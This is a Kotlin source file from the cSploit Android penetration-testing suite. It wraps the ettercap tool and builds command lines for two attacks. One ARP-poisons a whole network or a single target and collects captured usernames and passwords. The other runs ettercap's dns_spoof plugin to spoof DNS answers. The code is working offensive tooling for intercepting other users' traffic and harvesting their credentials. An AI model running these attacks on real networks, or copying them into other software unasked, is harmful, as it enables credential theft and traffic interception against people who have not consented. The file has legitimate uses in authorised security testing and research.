/*
 * This file is part of the cSploit.
 *
 * Copyleft of Massimo Dragano aka tux_mind <tux_mind@csploit.org>
 *
 * cSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * cSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with cSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.tools

import org.csploit.android.core.Child
import org.csploit.android.core.ChildManager
import org.csploit.android.core.Logger
import org.csploit.android.core.System
import org.csploit.android.events.Account
import org.csploit.android.events.Event
import org.csploit.android.events.Message
import org.csploit.android.events.Newline
import org.csploit.android.events.Ready
import org.csploit.android.net.Target

open class Ettercap : Tool() {

    init {
        mHandler = "ettercap"
        mCmdPrefix = null
    }

    abstract class OnAccountListener : Child.EventReceiver() {
        override fun onEvent(e: Event?) {
            if (e is Ready) {
                onReady()
            } else if (e is Account) {
                onAccount(e.protocol, e.address!!.getHostAddress(), e.username, e.password)
            } else {
                Logger.warning("unknown event: " + e)
            }
        }

        abstract fun onAccount(protocol: String?, address: String?, username: String?, password: String?)
        abstract fun onReady()
    }

    // TODO: ettercap has only implemented the onAccount() event
    abstract class OnDNSSpoofedReceiver : Child.EventReceiver() {
        override fun onEvent(e: Event?) {
            Logger.info("OnDNSSpooferReceiver() event: " + e)

            if (e is Ready) {
                onReady()
            } else if (e is Message) {
                Logger.info("OnDNSSpooferReceiver() message: " + e)
                if (e.severity == Message.Severity.ERROR)
                    onError(e.message)
            } else if (e is Newline) {
                Logger.info("OnDNSSpooferReceiver() Newline: " + e.toString())
                onSpoofed(e.toString())
            } else {
                onSpoofed(e.toString())
            }
        }

        abstract override fun onEnd(exitValue: Int)
        abstract fun onSpoofed(line: String?)
        abstract override fun onStderr(line: String?)
        abstract fun onError(error: String?)
        abstract fun onReady()
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun dissect(target: Target, listener: OnAccountListener?): Child {
        val sb = StringBuilder()

        sb.append("-Tpq -i ")
        try {
            sb.append(System.getNetwork()!!.getInterface()!!.getDisplayName())
        } catch (e: Exception) {
            System.errorLogging(e)
            throw ChildManager.ChildNotStartedException()
        }

        // poison the entire network
        if (target.getType() == Target.Type.NETWORK)
            sb.append(" /// ///")
        // router -> target poison
        else {
            sb.append(" /")
            sb.append(target.getCommandLineRepresentation())
            sb.append("// ///")
        }

        return super.async(sb.toString(), listener)
    }

    @Throws(ChildManager.ChildNotStartedException::class)
    open fun dnsSpoof(target: Target, listener: OnDNSSpoofedReceiver?): Child {
        val sb = StringBuilder()

        sb.append("-Tq -P dns_spoof -i ")

        try {
            sb.append(System.getNetwork()!!.getInterface()!!.getDisplayName())
        } catch (e: Exception) {
            System.errorLogging(e)
            throw ChildManager.ChildNotStartedException()
        }

        // poison the entire network
        if (target.getType() == Target.Type.NETWORK) {
            sb.append(" /// ///")
            // router -> target poison
        } else {
            sb.append(" /")
            sb.append(target.getCommandLineRepresentation())
            sb.append("// ")
            sb.append(" ///")
        }

        //sb.append(" 1>&2 ");

        return super.async(sb.toString(), listener)
    }
}
